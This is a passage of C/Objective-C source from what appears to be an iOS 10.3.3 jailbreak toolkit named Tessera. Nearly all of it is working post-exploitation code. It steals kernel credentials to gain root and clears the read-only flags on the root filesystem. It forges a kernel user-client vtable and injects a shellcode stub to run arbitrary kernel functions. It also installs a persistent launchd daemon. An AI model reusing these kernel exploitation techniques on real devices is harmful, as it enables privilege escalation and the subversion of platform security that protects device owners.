            kvread32(tp, bsd + 0x8, &pid) == 0 && pid == (uint32_t)mypid) {
            mytask = t; myproc = bsd; break;
        }
        t = next;
        if (t == ktask) break;
    }
    if (ktask) kvread32(tp, ktask + 0x22c, &kproc);
    if (kproc) kvread32(tp, kproc + 0x98, &kcred);
    NSLog(@"TESSERA-SPMOUNT creds pid=%d task=0x%x proc=0x%x kcred=0x%x uid=%d",
          mypid, (unsigned)mytask, (unsigned)myproc, (unsigned)kcred, getuid());
    if (mytask && myproc && kcred) {
        kvwrite32(tp, myproc + 0x98, kcred);
        setuid(0);
        setgid(0);
        NSLog(@"TESSERA-SPMOUNT after uid=%d euid=%d", getuid(), geteuid());
    }

    uint32_t rv = 0, vn = 0, mp = 0, mf = 0, mk = 0;
    kvread32(tp, kva_of(kb, 0x80456138u), &rv);
    vn = rv;
    if (vn) kvread32(tp, vn + 0x84, &mp);
    if (mp) { kvread32(tp, mp + 0x38, &mf); kvread32(tp, mp + 0x3c, &mk); }
    NSLog(@"TESSERA-SPMOUNT rootvnode=0x%x mp=0x%x mflag=0x%08x mkern=0x%08x",
          (unsigned)vn, (unsigned)mp, (unsigned)mf, (unsigned)mk);

    /* find mnt_data by scanning for the hfsmount back-pointer */
    uint32_t mdata = 0;
    for (uint32_t off = 0x40; off < 0x400 && mp; off += 4) {
        uint32_t p = 0, back = 0;
        if (kvread32(tp, mp + off, &p) != 0 || p < 0x80000000u) continue;
        kvread32(tp, p + 0x30, &back);
        if (back == mp) { mdata = p; break; }
    }
    uint32_t hf = 0, atrb = 0;
    if (mdata) { kvread32(tp, mdata, &hf); kvread32(tp, mdata + 0xb8, &atrb); }
    NSLog(@"TESSERA-SPMOUNT hfs=0x%x hfs_flags=0x%08x vcbAtrb=0x%08x",
          (unsigned)mdata, (unsigned)hf, (unsigned)atrb);

    const char *dev = "/dev/disk0s1s1";
    uint32_t mk2 = mk;
    if (mp) {
        kvwrite32(tp, mp + 0x38, mf & ~0x4000u);              /* hide MNT_ROOTFS */
        kvwrite32(tp, mp + 0x3c, mk & ~0x08000000u);          /* clear TYPENAME_OVERRIDE */
    }
    errno = 0;
    int r = mount("hfs", "/", 0x10000u, &dev);
    int e = errno;
    uint32_t mf2 = 0;
    if (mp) { kvread32(tp, mp + 0x38, &mf2); kvread32(tp, mp + 0x3c, &mk2); }
    NSLog(@"TESSERA-SPMOUNT mount=%d errno=%d mflag=0x%08x mkern=0x%08x",
          r, e, (unsigned)mf2, (unsigned)mk2);
    if (mdata) { kvread32(tp, mdata, &hf); kvread32(tp, mdata + 0xb8, &atrb); }
    NSLog(@"TESSERA-SPMOUNT post hfs_flags=0x%08x vcbAtrb=0x%08x", (unsigned)hf, (unsigned)atrb);
    if (mp) { kvwrite32(tp, mp + 0x38, mf); kvwrite32(tp, mp + 0x3c, mk); }
    probe_path("sp-write-usr", "/usr/.tessera-w", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    return 0x71;
}

/* Credential walk only (sock_port), no mount writes */
__attribute__((visibility("default")))
int tessera_spcreds(void)
{
    kptr_t kb = 0;
    mach_port_t tp = sock_port_get_tfp0(&kb);
    NSLog(@"TESSERA-SPCREDS tfp0=0x%x kbase=0x%x uid=%d pid=%d",
          (unsigned)tp, (unsigned)kb, getuid(), getpid());
    if (tp == MACH_PORT_NULL) return 0x80;
    init_kernel_memory(tp);
    uint32_t ktask = 0, mytask = 0, myproc = 0, kproc = 0, kcred = 0;
    kvread32(tp, kva_of(kb, 0x80456030u), &ktask);
    NSLog(@"TESSERA-SPCREDS kernel_task=0x%x", (unsigned)ktask);
    uint32_t t = ktask;
    int mypid = getpid();
    for (int i = 0; i < 2000 && t; i++) {
        uint32_t next = 0, bsd = 0, pid = 0;
        if (kvread32(tp, t + 0x18, &next) != 0) break;
        if (kvread32(tp, t + 0x22c, &bsd) == 0 && bsd &&
            kvread32(tp, bsd + 0x8, &pid) == 0 && pid == (uint32_t)mypid) {
            mytask = t; myproc = bsd;
            NSLog(@"TESSERA-SPCREDS found at iter=%d task=0x%x proc=0x%x", i, (unsigned)t, (unsigned)bsd);
            break;
        }
        t = next;
        if (t == ktask) break;
    }
    if (ktask) kvread32(tp, ktask + 0x22c, &kproc);
    if (kproc) kvread32(tp, kproc + 0x98, &kcred);
    NSLog(@"TESSERA-SPCREDS prog ktask=0x%x kproc=0x%x kcred=0x%x mytask=0x%x myproc=0x%x",
          (unsigned)ktask, (unsigned)kproc, (unsigned)kcred, (unsigned)mytask, (unsigned)myproc);
    if (mytask && myproc && kcred) {
        kvwrite32(tp, myproc + 0x98, kcred);
        setuid(0); setgid(0);
        NSLog(@"TESSERA-SPCREDS after uid=%d euid=%d", getuid(), geteuid());
    } else {
        NSLog(@"TESSERA-SPCREDS skip write (no validated proc)");
    }
    return 0x81;
}

/* Rootfs via data only: creds, find hfsmount, clear ro flags, probe write */
__attribute__((visibility("default")))
int tessera_sphfs(void)
{
    kptr_t kb = 0;
    mach_port_t tp = sock_port_get_tfp0(&kb);
    if (tp == MACH_PORT_NULL) { NSLog(@"TESSERA-SPHFS no tfp0"); return 0x90; }
    init_kernel_memory(tp);
    uint32_t ktask = 0, mytask = 0, myproc = 0, kproc = 0, kcred = 0;
    kvread32(tp, kva_of(kb, 0x80456030u), &ktask);
    uint32_t t = ktask; int mypid = getpid();
    for (int i = 0; i < 2000 && t; i++) {
        uint32_t next = 0, bsd = 0, pid = 0;
        if (kvread32(tp, t + 0x18, &next) != 0) break;
        if (kvread32(tp, t + 0x22c, &bsd) == 0 && bsd &&
            kvread32(tp, bsd + 0x8, &pid) == 0 && pid == (uint32_t)mypid) { mytask = t; myproc = bsd; break; }
        t = next; if (t == ktask) break;
    }
    if (ktask) kvread32(tp, ktask + 0x22c, &kproc);
    if (kproc) kvread32(tp, kproc + 0x98, &kcred);
    if (myproc && kcred) { kvwrite32(tp, myproc + 0x98, kcred); setuid(0); setgid(0); }
    g_tfp0 = tp; g_my_ucred = kcred; g_kernproc = kproc;
    NSLog(@"TESSERA-SPHFS uid=%d pid=%d proc=0x%x", getuid(), mypid, (unsigned)myproc);

    uint32_t vn = 0, mp = 0, mf = 0, mk = 0;
    kvread32(tp, kva_of(kb, 0x80456138u), &vn);
    if (vn) kvread32(tp, vn + 0x84, &mp);
    if (mp) { kvread32(tp, mp + 0x38, &mf); kvread32(tp, mp + 0x3c, &mk); }
    NSLog(@"TESSERA-SPHFS mp=0x%x mflag=0x%08x mkern=0x%08x", (unsigned)mp, (unsigned)mf, (unsigned)mk);

    /* find mnt_data: a heap pointer in the mount struct that points back to mp */
    uint32_t hfs = 0, hoff = 0, backoff = 0;
    for (uint32_t off = 0x40; off < 0x400 && mp && !hfs; off += 4) {
        uint32_t p = 0;
        if (kvread32(tp, mp + off, &p) != 0 || p < 0x80000000u || p > 0xf0000000u) continue;
        for (uint32_t q = 0; q < 0x100; q += 4) {
            uint32_t w = 0;
            if (kvread32(tp, p + q, &w) == 0 && w == mp) { hfs = p; hoff = off; backoff = q; break; }
        }
    }
    uint32_t hf = 0, atrb = 0;
    if (hfs) { kvread32(tp, hfs, &hf); kvread32(tp, hfs + 0xb8, &atrb); }
    NSLog(@"TESSERA-SPHFS hfs=0x%x off=0x%x back=0x%x hfs_flags=0x%08x vcbAtrb=0x%08x",
          (unsigned)hfs, (unsigned)hoff, (unsigned)backoff, (unsigned)hf, (unsigned)atrb);

    if (mp) { kvwrite32(tp, mp + 0x38, mf & ~1u); kvwrite32(tp, mp + 0x3c, mk & ~0x08000000u); }
    if (hfs) kvwrite32(tp, hfs, hf & ~1u);          /* clear HFS_READ_ONLY */
    uint32_t mf2 = 0;
    if (mp) kvread32(tp, mp + 0x38, &mf2);
    NSLog(@"TESSERA-SPHFS after mflag=0x%08x", (unsigned)mf2);
    probe_path("sphfs-write", "/usr/.tessera-w", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    return 0x91;
}

/* Stock stage 1 on sock_port: root -> rootfs writable (mount data flags)
   -> extract procyon -> reboot.  No v0rtex, no mount(2). */
/* ---- Tessera phased install --------------------------------------------
   Phase 1 (rootfs half survives?): extract everything except procyon's
   SpringBoard-disable plist.  Nothing here can take the UI down, so the
   next boot either shows the untether working (loader symlink is live) or
   a normal phone.
   Phase 2: the rootfs half is still present after a boot, so arm the
   untether (plist) and drop a rescue daemon that brings SpringBoard back
   if the boot chain does not finish.                                        */

static void tf_put(int fd, const char *p, size_t n)
{
    size_t off = 0;
    while (off < n) { ssize_t w = write(fd, p + off, n - off); if (w <= 0) break; off += (size_t)w; }
}

static void tf_write(char *path, const char *body, int len, int mode)
{
    int fd = open(path, O_CREAT | O_WRONLY | O_TRUNC, mode);
    if (fd < 0) { NSLog(@"TESSERA-WRITE open %s: %d", path, errno); return; }
    tf_put(fd, body, (size_t)len);
    if (fsync(fd) != 0) NSLog(@"TESSERA-WRITE fsync %s: %d", path, errno);
    fchmod(fd, mode);
    close(fd);
    NSLog(@"TESSERA-WRITE %s len=%d", path, len);
}

extern void syslog(int pri, const char *fmt, ...);

static void tf_mlog(const char *line)
{
    /* syslog is the reliable channel: the file below can become unwritable
       (root-owned / sandboxed) and then every stage goes silent. */
    syslog(3, "TESS %s", line);
    /* the old path is root-owned and no longer writable from the payload;
       fall back to files mobile can create */
    static const char *paths[] = {
        "/var/mobile/Media/tessera.log",
        "/var/mobile/Media/tl2.log",
        "/var/mobile/Media/tl3.log",
        "/var/mobile/Media/tessera-mobile.log",
    };
    /* Pin the first writable file for this process.  Otherwise the early
       pre-root lines can land in tl2.log and later root lines in tessera.log,
       splitting the only record of a scarce landing. */
    static int chosen = -1;
    unsigned begin = chosen >= 0 ? (unsigned)chosen : 0;
    unsigned end = chosen >= 0 ? begin + 1 : (unsigned)(sizeof paths / sizeof paths[0]);
    for (unsigned pi = begin; pi < end; pi++) {
        int fd = open(paths[pi], O_CREAT | O_WRONLY | O_APPEND, 0666);
        if (fd < 0) continue;
        if (chosen < 0) chosen = (int)pi;
        tf_put(fd, line, strlen(line));
        tf_put(fd, "\n", 1);
        fsync(fd);
        close(fd);
        return;
    }
}

static mach_port_t tf_root(uint32_t *kb_out, uint32_t *mp_out)
{
    char l[320];
    kptr_t kb = 0;
    mach_port_t tp = sock_port_get_tfp0(&kb);
    snprintf(l, sizeof l,
             "root exploit: tp=0x%x kb=0x%x selfproc=0x%x pid=%d uid=%d euid=%d",
             (unsigned)tp, (unsigned)kb, (unsigned)g_v0_self_proc, getpid(),
             getuid(), geteuid());
    tf_mlog(l);
    if (tp == MACH_PORT_NULL || kb < KERNEL_PHYS_BASE) return MACH_PORT_NULL;
    init_kernel_memory(tp);
    uint32_t ktask = 0, mytask = 0, myproc = 0, kproc = 0, kcred = 0;
    int rkt = kvread32(tp, kva_of(kb, 0x80456030u), &ktask);
    uint32_t direct_pid = 0;
    int rdirect = -1;
    if (g_v0_self_proc >= 0x80000000u) {
        rdirect = kvread32(tp, g_v0_self_proc + 0x8, &direct_pid);
        if (rdirect == 0 && direct_pid == (uint32_t)getpid())
            myproc = (uint32_t)g_v0_self_proc;
    }
    int walked = 0;
    if (!myproc) {
        uint32_t t = ktask;
        int mypid = getpid();
        for (walked = 0; walked < 2000 && t; walked++) {
            uint32_t next = 0, bsd = 0, pid = 0;
            if (kvread32(tp, t + 0x18, &next) != 0) break;
            if (kvread32(tp, t + 0x22c, &bsd) == 0 && bsd &&
                kvread32(tp, bsd + 0x8, &pid) == 0 &&
                pid == (uint32_t)mypid) {
                mytask = t;
                myproc = bsd;
                break;
            }
            t = next;
            if (t == ktask) break;
        }
    }
    if (myproc && g_v0_self_proc != myproc) g_v0_self_proc = myproc;
    int rkp = ktask ? kvread32(tp, ktask + 0x22c, &kproc) : -1;
    int rkc = kproc ? kvread32(tp, kproc + 0x98, &kcred) : -1;
    uint32_t oldcred = 0, newcred = 0;
    int roc = myproc ? kvread32(tp, myproc + 0x98, &oldcred) : -1;
    int rwc = (myproc && kcred) ? kvwrite32(tp, myproc + 0x98, kcred) : -1;
    int rnc = myproc ? kvread32(tp, myproc + 0x98, &newcred) : -1;
    errno = 0;
    int rgid = (rwc == 0 && newcred == kcred) ? setgid(0) : -1;
    int egid = errno;
    errno = 0;
    int ruid = (rwc == 0 && newcred == kcred) ? setuid(0) : -1;
    int euid = errno;
    snprintf(l, sizeof l,
             "root creds: rkt=%d ktask=0x%x direct_r=%d direct_pid=%u mytask=0x%x myproc=0x%x walked=%d rkp=%d kproc=0x%x rkc=%d kcred=0x%x old=0x%x write=%d readback=%d new=0x%x setgid=%d/%d setuid=%d/%d uid=%d euid=%d",
             rkt, ktask, rdirect, direct_pid, mytask, myproc, walked, rkp,
             kproc, rkc, kcred, oldcred, rwc, rnc, newcred, rgid, egid,
             ruid, euid, getuid(), geteuid());
    tf_mlog(l);
    g_tfp0 = tp; g_my_ucred = kcred; g_kernproc = kproc;
    uint32_t vn = 0, mp = 0, global_mp = 0, fdmp = 0, mf = 0, mk = 0;
    kptr_t fdvn = 0;
    int rvn = kvread32(tp, kva_of(kb, 0x80456138u), &vn);
    int rmp = vn ? kvread32(tp, vn + 0x84, &mp) : -1;
    global_mp = mp;
    if (myproc) {
        fdmp = (uint32_t)root_vnode_mount(tp, &fdvn);
        if (!mp && fdmp) mp = fdmp;
    }
    int rmf = mp ? kvread32(tp, mp + 0x38, &mf) : -1;
    int rmk = mp ? kvread32(tp, mp + 0x3c, &mk) : -1;
    snprintf(l, sizeof l,
             "root mount: rvn=%d rootvnode=0x%x rmp=%d global_mp=0x%x fdvnode=0x%x fd_mp=0x%x chosen=0x%x rmf=%d mf=0x%08x rmk=%d mk=0x%08x",
             rvn, vn, rmp, global_mp, (uint32_t)fdvn, fdmp, mp, rmf, mf,
             rmk, mk);
    tf_mlog(l);
    if (kb_out) *kb_out = (uint32_t)kb;
    if (mp_out) *mp_out = mp;
    errno = 0;
    return tp;
}

static const char *tf_rescue_sh =
"#!/bin/sh\n"
"exec >>/var/mobile/Media/tessera-boot.log 2>&1\n"
"echo \"=== tessera rescue boot\"\n"
"/bin/date\n"
"/bin/ls -l /usr/libexec/wifiFirmwareLoaderLegacy /usr/sbin/racoon /etc/racoon/racoon.conf /etc/racoon/stage2 /var/root/procyon/stage3.bin /usr/bin/procyon\n"
"/bin/cat /var/db/com.apple.xpc.launchd/disabled.plist\n"
"/bin/launchctl list | /usr/bin/grep -iE 'racoon|firmware|SpringBoard|backboard'\n"
"/bin/sleep 20\n"
"/bin/launchctl enable system/com.apple.backboardd\n"
"/bin/launchctl enable system/com.apple.SpringBoard\n"
"/bin/launchctl start system/com.apple.backboardd\n"
"/bin/launchctl start system/com.apple.SpringBoard\n"
"echo \"=== tessera rescue done\"\n";

static const char *tf_rescue_plist =
"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
"<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
"<plist version=\"1.0\">\n<dict>\n"
"<key>Label</key><string>com.tessera.rescue</string>\n"
"<key>ProgramArguments</key><array><string>/bin/sh</string><string>/var/root/tessera-rescue.sh</string></array>\n"
"<key>RunAtLoad</key><true/>\n"
"<key>KeepAlive</key><false/>\n"
"</dict>\n</plist>\n";

/* ---------------- kexec via a real IOSurfaceRootUserClient ----------------
   sockH3lix kutil.m ported to the sock_port tfp0 flow (32-bit).  We keep the
   real connection port and only swap its ip_kobject to a copy of the user
   client whose vtable is a copy with slot 0xE1 (IOUserClient::
   getExternalTrapForIndex) redirected to `ldr r0,[r0,#0xc]; bx lr`
   (static 0x802D1D45).  The trap then returns *(fake+0xC) = fake+0x100 as the
   IOExternalTrap*, which is why the {object, func, adjust} triple lives there.
   Every call must stay inside this process while the connection is open. */
#define KX_SLOT_TRAP   0xE1u        /* vtable slot, offset 0x384 */
#define KX_GADGET_LDR  0x802D1D45u  /* ldr r0,[r0,#0xc]; bx lr (static VA) */
#define KX_IP_KOBJECT  0x48u        /* kport_t.ip_kobject, 10.x 32-bit */

static mach_port_t g_kx_uc;
static uint32_t g_kx_port_kaddr, g_kx_real_obj, g_kx_fake_obj, g_kx_fake_vtab;
static int g_kx_state;              /* 1 = ready */

static int kx_init(mach_port_t tp, uint32_t kb)
{
    char l[220];
    uint32_t kslide = kslide_of(kb);
    mach_port_t svc = IOServiceGetMatchingService(kIOMasterPortDefault,
                                                  IOServiceMatching("IOSurfaceRoot"));
    if (!svc) { tf_mlog("kx: no IOSurfaceRoot"); return -1; }
    mach_port_t uc = 0;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &uc);
    (void)IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        snprintf(l, sizeof l, "kx: IOServiceOpen kr=0x%x", kr); tf_mlog(l);
        return -2;
    }
    uint32_t portk = (uint32_t)find_port(uc, task_self_addr());
    uint32_t obj = 0, vt = 0;
    if (portk >= 0x80000000u) obj = (uint32_t)kread_uintptr(portk + KX_IP_KOBJECT);
    if (obj >= 0x80000000u) vt = (uint32_t)kread_uintptr(obj);
    snprintf(l, sizeof l, "kx: uc=0x%x port=0x%x obj=0x%x vt=0x%x", uc, portk, obj, vt);
    tf_mlog(l);
    if (vt < 0x80000000u) return -3;

    uint32_t slot = (uint32_t)kread_uintptr(vt + KX_SLOT_TRAP * 4);
    uint32_t probe = (slot >= 0x80000000u) ? (uint32_t)kread_uintptr(slot & ~1u) : 0;
    snprintf(l, sizeof l, "kx: slot=0x%x probe=0x%08x", slot, probe);
    tf_mlog(l);
    if (probe != 0x47702000u) {          /* movs r0,#0 ; bx lr */
        tf_mlog("kx: slot guard failed, not getExternalTrapForIndex");
        return -4;
    }

    void *buf = malloc(0x1000);
    uint32_t vtab = (uint32_t)kmem_alloc(0x1000);
    uint32_t fake = (uint32_t)kmem_alloc(0x1000);
    if (!buf || !vtab || !fake) { if (buf) free(buf); tf_mlog("kx: alloc failed"); return -5; }
    if (kread(vt, buf, 0x1000) != 0x1000) { free(buf); tf_mlog("kx: vtab read short"); return -6; }
    if (kwrite(vtab, buf, 0x1000) != 0x1000) { free(buf); tf_mlog("kx: vtab write short"); return -7; }
    memset(buf, 0, 0x1000);
    if (kread(obj, buf, 0x5c) != 0x5c) { free(buf); tf_mlog("kx: client read short"); return -8; }
    if (kwrite(fake, buf, 0x5c) != 0x5c) { free(buf); tf_mlog("kx: client write short"); return -9; }
    free(buf);

    kwrite_uintptr(vtab + KX_SLOT_TRAP * 4, (uintptr_t)(kslide + KX_GADGET_LDR));
    kwrite_uintptr(fake, vtab);                 /* vtable */
    kwrite_uint32(fake + 0x04, 100);            /* OSObject retain count */
    kwrite_uintptr(fake + 0x0c, fake + 0x100);  /* trap pointer */
    kwrite_uint32(fake + 0x5c, 100);            /* IOUserClient __ipc */
    kwrite_uintptr(portk + KX_IP_KOBJECT, fake);
    g_kx_uc = uc; g_kx_port_kaddr = portk; g_kx_real_obj = obj;
    g_kx_fake_obj = fake; g_kx_fake_vtab = vtab; g_kx_state = 1;
    tf_mlog("kx: ready");
    return 0;
}

static uint32_t kx_call(uint32_t fn, uint32_t x0, uint32_t x1, uint32_t x2,
                        uint32_t x3, uint32_t x4, uint32_t x5, uint32_t x6)
{
    if (g_kx_state != 1) return 0xffffffffu;
    kwrite_uint32(g_kx_fake_obj + 0x100, x0);
    kwrite_uint32(g_kx_fake_obj + 0x104, fn);
    kwrite_uint32(g_kx_fake_obj + 0x108, 0);
    return (uint32_t)IOConnectTrap6(g_kx_uc, 0, x1, x2, x3, x4, x5, x6);
}

static void kx_term(void)
{
    if (g_kx_state == 1 && g_kx_port_kaddr)
        kwrite_uintptr(g_kx_port_kaddr + KX_IP_KOBJECT, g_kx_real_obj);
    g_kx_state = 0;
    /* the fake vtable/client allocations are intentionally leaked: these are
       memory-object mappings and mach_vm_deallocate on them asserts in VM */
}

/* ---- general kernel calls with stack arguments --------------------------
   The IOSurface trap dispatches r0-r6 only, so any primitive whose ABI puts
   arguments on the stack (5+ args, or a 64-bit arg before the 4th) is out of
   reach - which is exactly the case for buf_meta_bread(vp, blkno64, size,
   ctx, bpp).  A 60-byte Thumb stub in kernel memory closes the gap: it takes
   a table pointer in r0 (the trap's object) and assembles a full AAPCS call
   from 9 words: r0-r3, 4 stack words, fn.  Same risk class as the existing
   kexec work (a prefetch abort would panic-reboot before any transaction),
   and it is self-tested against the trap-called vfs_context_current before
   it is trusted. */
static uint32_t g_shim, g_shim_table, g_shim_out;
static int g_shim_ok;

/* Static addresses, all verified in the 10.3.3 iPhone5 kernelcache:
   _buf_meta_bread (vp, blkno64, size, ctx, bpp*) - ctx/bpp on the stack,
   _buf_dataptr, _buf_bdwrite (delayed-write release of a clean buffer:
   content-identical, so the eventual flush is a no-op write). */
#define TF_BUF_META_BREAD 0x800ed65eu
#define TF_BUF_DATAPTR    0x800e9db2u
#define TF_BUF_BDWRITE    0x800ed8f8u
#define TF_VFS_CTX_CUR    0x8011307eu

static int shim_init(mach_port_t tp, uint32_t kb)
{
    static const uint16_t code[] = {
        0xB510,                 /* push {r4, lr}                       */
        0x1C04,                 /* movs r4, r0        ; table          */
        0x6820,                 /* ldr  r0, [r4, #0]                   */
        0x6861,                 /* ldr  r1, [r4, #4]                   */
        0x68A2,                 /* ldr  r2, [r4, #8]                   */
        0x68E3,                 /* ldr  r3, [r4, #12]                  */
        0xB084,                 /* sub  sp, sp, #16                    */
        0xF8D4, 0xC010,         /* ldr.w ip, [r4, #16]                 */
        0xF8CD, 0xC000,         /* str.w ip, [sp, #0]                  */
        0xF8D4, 0xC014,         /* ldr.w ip, [r4, #20]                 */
        0xF8CD, 0xC004,         /* str.w ip, [sp, #4]                  */
        0xF8D4, 0xC018,         /* ldr.w ip, [r4, #24]                 */
        0xF8CD, 0xC008,         /* str.w ip, [sp, #8]                  */
        0xF8D4, 0xC01C,         /* ldr.w ip, [r4, #28]                 */
        0xF8CD, 0xC00C,         /* str.w ip, [sp, #12]                 */
        0xF8D4, 0xC020,         /* ldr.w ip, [r4, #32] ; fn            */
        0x47E0,                 /* blx  ip                             */
        0xB004,                 /* add  sp, sp, #16                    */
        0xBD10,                 /* pop  {r4, pc}                       */
    };
    uint32_t page = (uint32_t)kmem_alloc(0x400);
    if (page < 0x80000000u) { tf_mlog("shim: alloc failed"); return -1; }
    if (kwrite(page, code, sizeof code) != sizeof code) {
        tf_mlog("shim: write failed");
        return -2;
    }
    g_shim = page;
    g_shim_table = page + 0x100;
    g_shim_out = page + 0x200;
    /* self-test: the shim must return the same context as the trap call.
       (Direct kx_call here - shim_call still gates on g_shim_ok.) */
    uint32_t via_trap = kx_call((kslide_of(kb) + 0x8011307eu) | 1u, 0, 0, 0, 0, 0, 0, 0);
    uint32_t table[9] = { 0, 0, 0, 0, 0, 0, 0, 0, (kb + TF_VFS_CTX_CUR) | 1u };
    if (kwrite(g_shim_table, table, sizeof table) != sizeof table) {
        tf_mlog("shim: table write failed");
        return -4;
    }
    uint32_t via_shim = kx_call((g_shim) | 1u, g_shim_table, 0, 0, 0, 0, 0, 0);
    char l[120];
    snprintf(l, sizeof l, "shim: page=0x%x self-test trap=0x%x shim=0x%x",
             page, via_trap, via_shim);
    tf_mlog(l);
    g_shim_ok = (via_trap == via_shim && via_trap != 0xffffffffu);
    return g_shim_ok ? 0 : -3;
}

static uint32_t shim_call(uint32_t fn, uint32_t a0, uint32_t a1, uint32_t a2,
                          uint32_t a3, uint32_t s0, uint32_t s1, uint32_t s2,
                          uint32_t s3)
{
    if (!g_shim_ok) return 0xffffffffu;
    kwrite_uint32(g_shim_table + 0x00, a0);
    kwrite_uint32(g_shim_table + 0x04, a1);
    kwrite_uint32(g_shim_table + 0x08, a2);
    kwrite_uint32(g_shim_table + 0x0c, a3);
    kwrite_uint32(g_shim_table + 0x10, s0);
    kwrite_uint32(g_shim_table + 0x14, s1);
    kwrite_uint32(g_shim_table + 0x18, s2);
    kwrite_uint32(g_shim_table + 0x1c, s3);
    kwrite_uint32(g_shim_table + 0x20, fn | 1u);
    return kx_call((g_shim) | 1u, g_shim_table, 0, 0, 0, 0, 0, 0);
}

/* Read one block through the vnode's own VNOP chain (blockmap + strategy
   read), log what comes back, then release it delayed-write.  This is the
   exact operation end_transaction performs on journal-area buffers before
   they are written - if it fails here, the journal failure is structural. */
static void tf_probe_block(mach_port_t tp, uint32_t ks, uint32_t vnode,
                           uint32_t blk, uint32_t size, const char *tag)
{
    char l[240];
    unsigned char hdr[16];
    uint32_t ctx = kx_call((ks + TF_VFS_CTX_CUR) | 1u, 0, 0, 0, 0, 0, 0, 0);
    if (ctx < 0x80000000u) {
        tf_mlog("probe: no context, skipped");
        return;
    }
    kvwrite32(tp, g_shim_out, 0);                       /* bpp slot */
    uint32_t r = shim_call(ks + TF_BUF_META_BREAD, vnode, blk, 0, size,
                           ctx, g_shim_out, 0, 0);
    uint32_t bp = 0;
    kvread32(tp, g_shim_out, &bp);
    snprintf(l, sizeof l, "probe %s: vp=0x%x blk=%u size=%u bread=%d bp=0x%x",
             tag, vnode, blk, size, (int)r, bp);
    tf_mlog(l);
    if (r != 0 || bp < 0x80000000u) return;
    uint32_t dp = shim_call(ks + TF_BUF_DATAPTR, bp, 0, 0, 0, 0, 0, 0, 0);
    if (dp >= 0x80000000u && kread(dp, hdr, sizeof hdr) == sizeof hdr) {
        uint32_t w0 = (uint32_t)hdr[0] | ((uint32_t)hdr[1] << 8) |
                      ((uint32_t)hdr[2] << 16) | ((uint32_t)hdr[3] << 24);
        uint32_t w1 = (uint32_t)hdr[8] | ((uint32_t)hdr[9] << 8) |
                      ((uint32_t)hdr[10] << 16) | ((uint32_t)hdr[11] << 24);
        uint32_t w2 = (uint32_t)hdr[12] | ((uint32_t)hdr[13] << 8) |
                      ((uint32_t)hdr[14] << 16) | ((uint32_t)hdr[15] << 24);
        snprintf(l, sizeof l,
                 "probe %s: dataptr=0x%x w0=0x%08x w2=0x%08x w3=0x%08x",
                 tag, dp, w0, w1, w2);
        tf_mlog(l);
    } else {
        tf_mlog("probe: dataptr unreadable");
    }
    uint32_t wr = shim_call(ks + TF_BUF_BDWRITE, bp, 0, 0, 0, 0, 0, 0, 0);
    snprintf(l, sizeof l, "probe %s: bdwrite=%d (release, unchanged content)",
             tag, (int)wr);
    tf_mlog(l);
}

/* Journal-file probe: find jnl->vnode (J+0x18 / J+0x28, whichever points at
   a vnode of this mount) and read the journal header block through it. */
static void tf_probe_journal(mach_port_t tp, uint32_t ks, uint32_t hfsmp,
                             uint32_t mp, const char *tag)
{
    char l[160];
    uint32_t J = 0;
    kvread32(tp, hfsmp + 0x3bc, &J);
    if (J < 0x80000000u) { tf_mlog("probe: no journal object"); return; }
    uint32_t jvnode = 0;
    static const uint32_t offs[] = { 0x18, 0x28 };
    for (unsigned i = 0; i < sizeof offs / sizeof offs[0] && !jvnode; i++) {
        uint32_t v = 0, vmnt = 0;
        kvread32(tp, J + offs[i], &v);
        if (v < 0x80000000u) continue;
        if (kvread32(tp, v + 0x84, &vmnt) == 0 && vmnt == mp) jvnode = v;
    }
    snprintf(l, sizeof l, "probe %s: jnl=0x%x jvnode=0x%x", tag, J, jvnode);
    tf_mlog(l);
    if (!jvnode) {
        tf_mlog("probe: journal vnode not identified");
        return;
    }
    /* journal header block: magic 0x4a4e4c78 at offset 0, start @8, end @0x10 */
    tf_probe_block(tp, ks, jvnode, 0, 1024, tag);
}



/* Journal state, straight from hfs-366.70.1 struct journal (armv7, 8-byte
   locks), reached via hfsmp->jnl (+0x3BC).  Proves whether the transaction
   was committed and whether home-location I/O completed; hfs_header_dirty==0
   proves none of this. */
static void journal_log(mach_port_t tp, uint32_t hfsmp, const char *tag)
{
    char l[240];
    uint32_t J = 0, H = 0;
    if (!hfsmp) { tf_mlog("jrn: no hfsmp"); return; }
    kvread32(tp, hfsmp + 0x3bc, &J);
    if (J < 0x80000000u) {
        snprintf(l, sizeof l, "jrn %s: jnl=0x%x", tag, J);
        tf_mlog(l);
        return;
    }
    uint32_t fl = 0, ab = 0, fls = 0, aio = 0, wh = 0, whf = 0;
    uint32_t cur = 0, comp = 0, act = 0, nst = 0, aS = 0, err = 0;
    kvread32(tp, J + 0x38, &fl);
    kvread32(tp, J + 0x40, &ab);
    kvread32(tp, J + 0x44, &fls);
    kvread32(tp, J + 0x48, &aio);
    kvread32(tp, J + 0x4c, &wh);
    kvread32(tp, J + 0x50, &whf);
    kvread32(tp, J + 0x68, &H);
    kvread32(tp, J + 0x84, &cur);
    kvread32(tp, J + 0x88, &comp);
    kvread32(tp, J + 0x8c, &act);
    kvread32(tp, J + 0x90, &nst);
    kvread32(tp, J + 0x9c, &aS);
    kvread32(tp, J + 0x12c, &err);
    snprintf(l, sizeof l,
             "jrn %s: J=0x%x fl=0x%x ab=%u fls=%u aio=%u wh=%u whf=%u err=%u nst=%u cur=0x%x act=0x%x",
             tag, J, fl, ab, fls, aio, wh, whf, err, nst, cur, act);
    tf_mlog(l);
    if (H >= 0x80000000u) {
        uint32_t magic = 0, seq = 0, hs = 0, he = 0, hsz = 0;
        kvread32(tp, H + 0x00, &magic);
        kvread32(tp, H + 0x08, &hs);
        kvread32(tp, H + 0x10, &he);
        kvread32(tp, H + 0x18, &hsz);
        kvread32(tp, H + 0x2c, &seq);
        snprintf(l, sizeof l,
                 "jrn %s: H=0x%x magic=0x%08x start=0x%x end=0x%x size=0x%x seq=0x%x activate=0x%x",
                 tag, H, magic, hs, he, hsz, seq, aS);
        tf_mlog(l);
    }
}

/* Deterministic write-open classification, per IOStorageFamily:
   devvp+0x4c -> specinfo, +0x0c -> rdev; MinorSlot via
   gIOMediaBSDClientGlobals gives bdevOpenLevel, whose 0x2 bit is writer. */
struct tf_dev_open {
